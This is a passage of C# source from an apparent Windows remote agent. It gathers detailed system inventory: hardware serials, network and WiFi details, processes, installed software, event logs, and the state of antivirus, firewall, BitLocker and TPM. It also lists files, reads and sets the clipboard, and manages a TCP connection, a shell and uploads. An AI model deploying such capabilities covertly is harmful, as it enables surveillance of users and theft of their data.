                        sb.Append($"\"model\":\"{Escape(diskModel)}\",");
                        sb.Append($"\"serial\":\"{Escape(diskSerial)}\",");
                        sb.Append($"\"total_bytes\":{d.TotalSize},");
                        sb.Append($"\"free_bytes\":{d.AvailableFreeSpace},");
                        sb.Append($"\"used_bytes\":{d.TotalSize - d.AvailableFreeSpace},");
                        sb.Append($"\"is_system\":{(d.Name.StartsWith(Path.GetPathRoot(Environment.SystemDirectory) ?? "C:\\") ? "true" : "false")}");
                        sb.Append('}');
                    }
                    catch { }
                }
            }
            catch { }
            sb.Append("],");

            // ── Partitions ───────────────────────────────────────────────
            sb.Append("\"partitions\":[");
            {
                bool first = true;
                foreach (var p in WmiQuery("SELECT DeviceID, VolumeName, FileSystem, Size, FreeSpace, Bootable FROM Win32_LogicalDisk WHERE DriveType = 3"))
                {
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"device_id\":\"{Escape(SafeStr(p["DeviceID"]))}\",");
                    sb.Append($"\"volume_name\":\"{Escape(SafeStr(p["VolumeName"]))}\",");
                    sb.Append($"\"file_system\":\"{Escape(SafeStr(p["FileSystem"]))}\",");
                    sb.Append($"\"size\":{SafeLong(p["Size"])},");
                    sb.Append($"\"free\":{SafeLong(p["FreeSpace"])},");
                    sb.Append($"\"bootable\":{(SafeBool(p["Bootable"]) ? "true" : "false")}");
                    sb.Append('}');
                }
            }
            sb.Append("],");

            // ── Network adapters ────────────────────────────────────────
            sb.Append("\"network_adapters\":[");
            try
            {
                bool first = true;
                foreach (var ni in NetworkInterface.GetAllNetworkInterfaces())
                {
                    if (ni.NetworkInterfaceType == NetworkInterfaceType.Loopback) continue;
                    if (!first) sb.Append(',');
                    first = false;

                    var props = ni.GetIPProperties();
                    string ipv4 = "", ipv6 = "", gateway = "", subnet = "";
                    foreach (var ua in props.UnicastAddresses)
                    {
                        if (ua.Address.AddressFamily == AddressFamily.InterNetwork)
                        {
                            ipv4 = ua.Address.ToString();
                            subnet = ua.IPv4Mask?.ToString() ?? "";
                            break;
                        }
                    }
                    foreach (var ua in props.UnicastAddresses)
                    {
                        if (ua.Address.AddressFamily == AddressFamily.InterNetworkV6)
                        {
                            ipv6 = ua.Address.ToString();
                            break;
                        }
                    }
                    foreach (var gw in props.GatewayAddresses)
                    {
                        if (gw.Address.AddressFamily == AddressFamily.InterNetwork)
                        {
                            gateway = gw.Address.ToString();
                            break;
                        }
                    }
                    var dns = string.Join(",", props.DnsAddresses
                        .Where(a => a.AddressFamily == AddressFamily.InterNetwork)
                        .Select(a => a.ToString()));

                    var mac = ni.GetPhysicalAddress();
                    string macStr = mac.GetAddressBytes().Length > 0
                        ? string.Join(":", mac.GetAddressBytes().Select(b => b.ToString("X2")))
                        : "";

                    long speed = 0;
                    try { speed = ni.Speed; } catch { }

                    bool dhcp = false;
                    try { dhcp = props.GetIPv4Properties()?.IsDhcpEnabled ?? false; } catch { }

                    sb.Append('{');
                    sb.Append($"\"name\":\"{Escape(ni.Name)}\",");
                    sb.Append($"\"description\":\"{Escape(ni.Description)}\",");
                    sb.Append($"\"type\":\"{Escape(ni.NetworkInterfaceType.ToString())}\",");
                    sb.Append($"\"status\":\"{Escape(ni.OperationalStatus.ToString())}\",");
                    sb.Append($"\"ipv4\":\"{Escape(ipv4)}\",");
                    sb.Append($"\"ipv6\":\"{Escape(ipv6)}\",");
                    sb.Append($"\"subnet\":\"{Escape(subnet)}\",");
                    sb.Append($"\"gateway\":\"{Escape(gateway)}\",");
                    sb.Append($"\"dns\":\"{Escape(dns)}\",");
                    sb.Append($"\"mac\":\"{Escape(macStr)}\",");
                    sb.Append($"\"speed_bps\":{speed},");
                    sb.Append($"\"dhcp\":{(dhcp ? "true" : "false")}");
                    sb.Append('}');
                }
            }
            catch { }
            sb.Append("],");

            // ── WiFi SSID via netsh ──────────────────────────────────────
            string wifiSsid = "";
            string wifiSignal = "";
            try
            {
                var psi = new System.Diagnostics.ProcessStartInfo
                {
                    FileName = "netsh",
                    Arguments = "wlan show interfaces",
                    RedirectStandardOutput = true,
                    UseShellExecute = false,
                    CreateNoWindow = true,
                };
                using var p = System.Diagnostics.Process.Start(psi);
                if (p != null)
                {
                    var output = p.StandardOutput.ReadToEnd();
                    p.WaitForExit(2000);
                    foreach (var line in output.Split('\n'))
                    {
                        var trimmed = line.Trim();
                        if (trimmed.StartsWith("SSID") && trimmed.Contains(":"))
                            wifiSsid = trimmed.Substring(trimmed.IndexOf(':') + 1).Trim();
                        if (trimmed.StartsWith("Signal") && trimmed.Contains(":"))
                            wifiSignal = trimmed.Substring(trimmed.IndexOf(':') + 1).Trim();
                    }
                }
            }
            catch { }
            sb.Append($"\"wifi_ssid\":\"{Escape(wifiSsid)}\",");
            sb.Append($"\"wifi_signal\":\"{Escape(wifiSignal)}\",");

            // ── BIOS ─────────────────────────────────────────────────────
            sb.Append("\"bios\":{");
            foreach (var b in WmiQuery("SELECT Manufacturer, SMBIOSBIOSVersion, ReleaseDate, SerialNumber, Name FROM Win32_BIOS"))
            {
                sb.Append($"\"manufacturer\":\"{Escape(SafeStr(b["Manufacturer"]))}\",");
                sb.Append($"\"version\":\"{Escape(SafeStr(b["SMBIOSBIOSVersion"]))}\",");
                sb.Append($"\"release_date\":\"{Escape(SafeStr(b["ReleaseDate"]))}\",");
                sb.Append($"\"serial\":\"{Escape(SafeStr(b["SerialNumber"]))}\",");
                sb.Append($"\"name\":\"{Escape(SafeStr(b["Name"]))}\"");
                break;
            }
            sb.Append("},");

            // ── Motherboard ──────────────────────────────────────────────
            sb.Append("\"motherboard\":{");
            foreach (var m in WmiQuery("SELECT Manufacturer, Product, SerialNumber, Version FROM Win32_BaseBoard"))
            {
                sb.Append($"\"manufacturer\":\"{Escape(SafeStr(m["Manufacturer"]))}\",");
                sb.Append($"\"product\":\"{Escape(SafeStr(m["Product"]))}\",");
                sb.Append($"\"serial\":\"{Escape(SafeStr(m["SerialNumber"]))}\",");
                sb.Append($"\"version\":\"{Escape(SafeStr(m["Version"]))}\"");
                break;
            }
            sb.Append("},");

            // ── Boot mode / Secure Boot ──────────────────────────────────
            string bootMode = "Unknown";
            try
            {
                if (GetFirmwareType(out int fw))
                {
                    bootMode = fw switch { 1 => "BIOS", 2 => "UEFI", _ => "Unknown" };
                }
            }
            catch { }
            bool secureBoot = false;
            try
            {
                using var key = Registry.LocalMachine.OpenSubKey(
                    @"SYSTEM\CurrentControlSet\Control\SecureBoot\State");
                var val = key?.GetValue("UEFISecureBootEnabled");
                secureBoot = val is int v && v == 1;
            }
            catch { }
            sb.Append($"\"boot_mode\":\"{Escape(bootMode)}\",");
            sb.Append($"\"secure_boot\":{(secureBoot ? "true" : "false")},");

            // ── GPU ──────────────────────────────────────────────────────
            sb.Append("\"gpus\":[");
            {
                bool first = true;
                foreach (var g in WmiQuery("SELECT Name, AdapterRAM, DriverVersion, VideoProcessor, DriverDate FROM Win32_VideoController"))
                {
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"name\":\"{Escape(SafeStr(g["Name"]))}\",");
                    sb.Append($"\"vram_bytes\":{SafeLong(g["AdapterRAM"])},");
                    sb.Append($"\"driver_version\":\"{Escape(SafeStr(g["DriverVersion"]))}\",");
                    sb.Append($"\"driver_date\":\"{Escape(SafeStr(g["DriverDate"]))}\",");
                    sb.Append($"\"processor\":\"{Escape(SafeStr(g["VideoProcessor"]))}\"");
                    sb.Append('}');
                }
            }
            sb.Append("],");

            // ── Displays ─────────────────────────────────────────────────
            sb.Append("\"displays\":[");
            {
                bool first = true;
                foreach (var d in WmiQuery("SELECT CurrentHorizontalResolution, CurrentVerticalResolution, CurrentRefreshRate, VideoModeDescription FROM Win32_VideoController"))
                {
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"width\":{SafeInt(d["CurrentHorizontalResolution"])},");
                    sb.Append($"\"height\":{SafeInt(d["CurrentVerticalResolution"])},");
                    sb.Append($"\"refresh_hz\":{SafeInt(d["CurrentRefreshRate"])},");
                    sb.Append($"\"mode\":\"{Escape(SafeStr(d["VideoModeDescription"]))}\"");
                    sb.Append('}');
                }
            }
            sb.Append("],");

            // ── Battery ──────────────────────────────────────────────────
            sb.Append("\"battery\":");
            {
                var b = WmiQuery("SELECT Name, EstimatedChargeRemaining, BatteryStatus, EstimatedRunTime FROM Win32_Battery").FirstOrDefault();
                if (b != null)
                {
                    sb.Append('{');
                    sb.Append("\"present\":true,");
                    sb.Append($"\"name\":\"{Escape(SafeStr(b["Name"]))}\",");
                    sb.Append($"\"charge_percent\":{SafeInt(b["EstimatedChargeRemaining"])},");
                    sb.Append($"\"status_code\":{SafeInt(b["BatteryStatus"])},");
                    sb.Append($"\"status\":\"{Escape(GetBatteryStatus(SafeInt(b["BatteryStatus"])))}\",");
                    sb.Append($"\"estimated_minutes\":{SafeInt(b["EstimatedRunTime"])}");
                    sb.Append('}');
                }
                else sb.Append("{\"present\":false}");
            }
            sb.Append(",");

            // ── Processes (top 15 by RAM) ────────────────────────────────
            try
            {
                var procs = System.Diagnostics.Process.GetProcesses();
                var top = procs
                    .Where(p => { try { return p.WorkingSet64 > 0; } catch { return false; } })
                    .OrderByDescending(p => { try { return p.WorkingSet64; } catch { return 0; } })
                    .Take(15)
                    .Select(p =>
                    {
                        try
                        {
                            return new
                            {
                                name = p.ProcessName,
                                pid = p.Id,
                                ram = p.WorkingSet64,
                                path = TryGetPath(p),
                                threads = p.Threads.Count
                            };
                        }
                        catch { return null; }
                    })
                    .Where(x => x != null)
                    .ToList();

                sb.Append($"\"process_count\":{procs.Length},");
                sb.Append("\"top_processes\":[");
                bool first = true;
                foreach (var p in top)
                {
                    if (p == null) continue;
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"name\":\"{Escape(p.name)}\",");
                    sb.Append($"\"pid\":{p.pid},");
                    sb.Append($"\"ram_bytes\":{p.ram},");
                    sb.Append($"\"threads\":{p.threads},");
                    sb.Append($"\"path\":\"{Escape(p.path)}\"");
                    sb.Append('}');
                }
                sb.Append("],");
            }
            catch { sb.Append("\"process_count\":0,\"top_processes\":[],"); }

            // ── Services ─────────────────────────────────────────────────
            int serviceTotal = 0, serviceRunning = 0;
            foreach (var svc in WmiQuery("SELECT State FROM Win32_Service"))
            {
                serviceTotal++;
                if (SafeStr(svc["State"]) == "Running") serviceRunning++;
            }
            sb.Append($"\"services\":{{\"total\":{serviceTotal},\"running\":{serviceRunning}}},");

            // ── Security ─────────────────────────────────────────────────
            sb.Append("\"security\":{");
            bool defenderRealtime = false;
            bool firewallOn = false;
            bool uacEnabled = false;
            bool bitlockerEnabled = false;
            int tpmVersion = 0;

            foreach (var av in WmiQuery("SELECT RealTimeProtectionEnabled FROM AntiVirusProduct", "root\\SecurityCenter2"))
            {
                if (SafeBool(av["RealTimeProtectionEnabled"])) defenderRealtime = true;
                break;
            }
            foreach (var fw in WmiQuery("SELECT FirewallEnabled FROM FirewallProduct", "root\\SecurityCenter2"))
            {
                firewallOn = SafeBool(fw["FirewallEnabled"]);
                break;
            }
            try
            {
                using var key = Registry.LocalMachine.OpenSubKey(
                    @"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System");
                var val = key?.GetValue("EnableLUA");
                uacEnabled = val is int v && v == 1;
            }
            catch { }
            foreach (var o in WmiQuery("SELECT ProtectionStatus FROM Win32_EncryptableVolume", "root\\CIMV2\\Security\\MicrosoftVolumeEncryption"))
            {
                if (SafeInt(o["ProtectionStatus"]) == 1) bitlockerEnabled = true;
                break;
            }
            foreach (var t in WmiQuery("SELECT SpecVersion FROM Win32_Tpm", "root\\CIMV2\\Security\\MicrosoftTpm"))
            {
                var ver = SafeStr(t["SpecVersion"]);
                if (ver.StartsWith("2")) tpmVersion = 2;
                else if (ver.StartsWith("1")) tpmVersion = 1;
                break;
            }

            sb.Append($"\"defender_realtime\":{(defenderRealtime ? "true" : "false")},");
            sb.Append($"\"firewall_enabled\":{(firewallOn ? "true" : "false")},");
            sb.Append($"\"uac_enabled\":{(uacEnabled ? "true" : "false")},");
            sb.Append($"\"bitlocker_enabled\":{(bitlockerEnabled ? "true" : "false")},");
            sb.Append($"\"tpm_version\":{tpmVersion}");
            sb.Append("},");

            // ── Updates ──────────────────────────────────────────────────
            sb.Append("\"updates\":{");
            {
                var dates = new List<DateTime>();
                int count = 0;
                foreach (var q in WmiQuery("SELECT HotFixID, InstalledOn, Description FROM Win32_QuickFixEngineering"))
                {
                    count++;
                    var installedOn = SafeStr(q["InstalledOn"]);
                    if (DateTime.TryParse(installedOn, out var dt)) dates.Add(dt);
                }
                dates.Sort();
                var lastDate = dates.Count > 0 ? dates[dates.Count - 1].ToString("yyyy-MM-dd") : "";
                sb.Append($"\"count\":{count},");
                sb.Append($"\"last_installed\":\"{Escape(lastDate)}\"");
            }
            sb.Append("},");

            // ── Local users ──────────────────────────────────────────────
            sb.Append("\"users\":[],");

            // ── Printers ─────────────────────────────────────────────────
            sb.Append("\"printers\":[");
            {
                bool first = true;
                foreach (var p in WmiQuery("SELECT Name, DriverName, PortName, Default FROM Win32_Printer"))
                {
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"name\":\"{Escape(SafeStr(p["Name"]))}\",");
                    sb.Append($"\"driver\":\"{Escape(SafeStr(p["DriverName"]))}\",");
                    sb.Append($"\"port\":\"{Escape(SafeStr(p["PortName"]))}\",");
                    sb.Append($"\"default\":{(SafeBool(p["Default"]) ? "true" : "false")}");
                    sb.Append('}');
                }
            }
            sb.Append("],");

            // ── USB devices ──────────────────────────────────────────────
            sb.Append("\"usb_devices\":[],");

            // ── Installed software (registry) ────────────────────────────
            sb.Append("\"software\":[");
            {
                var entries = new List<(string name, string version, string publisher, string installDate)>();
                void AddFromReg(string regPath)
                {
                    try
                    {
                        using var key = Registry.LocalMachine.OpenSubKey(regPath);
                        if (key == null) return;
                        foreach (var sub in key.GetSubKeyNames())
                        {
                            try
                            {
                                using var sk = key.OpenSubKey(sub);
                                if (sk == null) continue;
                                var name = SafeStr(sk.GetValue("DisplayName"));
                                if (string.IsNullOrEmpty(name)) continue;
                                entries.Add((
                                    name,
                                    SafeStr(sk.GetValue("DisplayVersion")),
                                    SafeStr(sk.GetValue("Publisher")),
                                    SafeStr(sk.GetValue("InstallDate"))
                                ));
                            }
                            catch { }
                        }
                    }
                    catch { }
                }
                AddFromReg(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall");
                AddFromReg(@"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall");

                var distinct = entries
                    .GroupBy(e => e.name)
                    .Select(g => g.First())
                    .OrderBy(e => e.name)
                    .Take(50)
                    .ToList();

                bool first = true;
                foreach (var e in distinct)
                {
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"name\":\"{Escape(e.name)}\",");
                    sb.Append($"\"version\":\"{Escape(e.version)}\",");
                    sb.Append($"\"publisher\":\"{Escape(e.publisher)}\",");
                    sb.Append($"\"install_date\":\"{Escape(e.installDate)}\"");
                    sb.Append('}');
                }
                sb.Append($"],\"software_count\":{entries.Count},");
            }

            // ── Recent event log entries ─────────────────────────────────
            sb.Append("\"events\":[");
            try
            {
                var events = new List<(string log, string time, string level, string source, string message)>();
                void ReadLog(string logName, int max)
                {
                    try
                    {
                        using var log = new System.Diagnostics.EventLog(logName);
                        var entries = log.Entries.Cast<System.Diagnostics.EventLogEntry>()
                            .OrderByDescending(e => e.TimeGenerated)
                            .Take(max);
                        foreach (var e in entries)
                        {
                            events.Add((
                                logName,
                                e.TimeGenerated.ToString("yyyy-MM-dd HH:mm"),
                                e.EntryType.ToString(),
                                e.Source,
                                e.Message?.Length > 200 ? e.Message.Substring(0, 200) + "…" : e.Message ?? ""
                            ));
                        }
                    }
                    catch { }
                }
                ReadLog("System", 10);
                ReadLog("Application", 10);

                bool first = true;
                foreach (var e in events)
                {
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"log\":\"{Escape(e.log)}\",");
                    sb.Append($"\"time\":\"{Escape(e.time)}\",");
                    sb.Append($"\"level\":\"{Escape(e.level)}\",");
                    sb.Append($"\"source\":\"{Escape(e.source)}\",");
                    sb.Append($"\"message\":\"{Escape(e.message)}\"");
                    sb.Append('}');
                }
            }
            catch { }
            sb.Append("],");

            // ── Agent metadata ───────────────────────────────────────────
            sb.Append("\"agent\":{");
            sb.Append("\"version\":\"1.0.0\",");
            sb.Append($"\"collection_time\":{nowEpoch},");
            sb.Append($"\"collection_time_human\":\"{Escape(DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"))}\"");
            sb.Append("}");

            sb.Append('}');
            return sb.ToString();
        }

        // ── WMI helpers ─────────────────────────────────────────────────

        private static IEnumerable<ManagementBaseObject> WmiQuery(string query, string? scope = null)
        {
            var results = new List<ManagementBaseObject>();
            try
            {
                var options = new System.Management.EnumerationOptions { Timeout = TimeSpan.FromSeconds(5) };
                using var searcher = scope == null
                    ? new ManagementObjectSearcher(query)
                    : new ManagementObjectSearcher(scope, query);
                searcher.Options = options;
                foreach (var o in searcher.Get())
                {
                    results.Add(o);
                }
            }
            catch { }
            return results;
        }

        private static string TryGetPath(System.Diagnostics.Process p)
        {
            try { return p.MainModule?.FileName ?? ""; }
            catch { return ""; }
        }

        private static string GetBatteryStatus(int code) => code switch
        {
            1 => "Discharging",
            2 => "On AC",
            3 => "Fully Charged",
            4 => "Low",
            5 => "Critical",
            6 => "Charging",
            7 => "Charging+High",
            8 => "Charging+Low",
            9 => "Charging+Critical",
            10 => "Undefined",
            11 => "Partially Charged",
            _ => "Unknown"
        };

        // ── WMI safe getters ────────────────────────────────────────────
        private static string SafeStr(object? o) => o?.ToString() ?? "";
        private static int SafeInt(object? o) => int.TryParse(o?.ToString() ?? "0", out var v) ? v : 0;
        private static long SafeLong(object? o) => long.TryParse(o?.ToString() ?? "0", out var v) ? v : 0;
        private static bool SafeBool(object? o)
        {
            if (o == null) return false;
            if (o is bool b) return b;
            var s = o.ToString()?.ToLowerInvariant();
            return s == "true" || s == "1";
        }

        private static string StorageInfoJson()
        {
            var root = Path.GetPathRoot(Environment.SystemDirectory) ?? "C:\\";
            var info = new DriveInfo(root);
            return $"{{\"success\":true,\"drive\":\"{Escape(root)}\",\"total\":{info.TotalSize},\"free\":{info.AvailableFreeSpace}}}";
        }

        private static string ListFiles(string path)
        {
            try
            {
                if (string.IsNullOrWhiteSpace(path)) path = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
                if (!Directory.Exists(path)) return "{\"success\":false,\"error\":\"not a directory\"}";
                var sb = new StringBuilder("{\"success\":true,\"path\":\"" + Escape(path) + "\",\"entries\":[");
                bool first = true;
                foreach (var e in Directory.EnumerateFileSystemEntries(path))
                {
                    if (!first) sb.Append(',');
                    first = false;
                    bool isDir = Directory.Exists(e);
                    long size = isDir ? 0 : new FileInfo(e).Length;
                    long modified = 0;
                    try
                    {
                        modified = isDir
                            ? new DirectoryInfo(e).LastWriteTime.ToUniversalTime().Subtract(DateTime.UnixEpoch).Ticks / 10000
                            : new FileInfo(e).LastWriteTime.ToUniversalTime().Subtract(DateTime.UnixEpoch).Ticks / 10000;
                    }
                    catch { }
                    sb.Append($"{{\"name\":\"{Escape(Path.GetFileName(e))}\",\"dir\":{(isDir ? "true" : "false")},\"size\":{size},\"modified\":{modified}}}");
                }
                sb.Append("]}");
                return sb.ToString();
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string ClipboardGet()
        {
            try
            {
                if (!OpenClipboard(IntPtr.Zero))
                    return "{\"success\":false,\"error\":\"open failed\"}";
                try
                {
                    var h = GetClipboardData(CF_UNICODETEXT);
                    if (h == IntPtr.Zero)
                        return "{\"success\":true,\"text\":\"\"}";
                    var p = GlobalLock(h);
                    if (p == IntPtr.Zero)
                        return "{\"success\":false,\"error\":\"lock failed\"}";
                    try
                    {
                        var text = Marshal.PtrToStringUni(p) ?? "";
                        return $"{{\"success\":true,\"text\":\"{Escape(text)}\"}}";
                    }
                    finally { GlobalUnlock(h); }
                }
                finally { CloseClipboard(); }
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string ClipboardSet(string args)
        {
            try
            {
                var idx = args.IndexOf('|');
                var text = idx < 0 ? args : args.Substring(0, idx);
                var bytes = Encoding.Unicode.GetBytes(text + "\0");
                var hGlobal = GlobalAlloc(GMEM_MOVEABLE, (UIntPtr)bytes.Length);
                if (hGlobal == IntPtr.Zero)
                    return "{\"success\":false,\"error\":\"alloc failed\"}";
                var p = GlobalLock(hGlobal);
                if (p == IntPtr.Zero)
                {
                    GlobalFree(hGlobal);
                    return "{\"success\":false,\"error\":\"lock failed\"}";
                }
                try { Marshal.Copy(bytes, 0, p, bytes.Length); }
                finally { GlobalUnlock(hGlobal); }

                if (!OpenClipboard(IntPtr.Zero))
                {
                    GlobalFree(hGlobal);
                    return "{\"success\":false,\"error\":\"open failed\"}";
                }
                try
                {
                    EmptyClipboard();
                    if (SetClipboardData(CF_UNICODETEXT, hGlobal) == IntPtr.Zero)
                    {
                        GlobalFree(hGlobal);
                        return "{\"success\":false,\"error\":\"set failed\"}";
                    }
                }
                finally { CloseClipboard(); }
                return "{\"success\":true}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        public void Dispose()
        {
            _running = false;
            ShellKill();
            _pendingUploadData?.Dispose();
            try { _writer?.Dispose(); } catch { }
            try { _reader?.Dispose(); } catch { }
            try { _tcp?.Close(); } catch { }
        }
    }
}
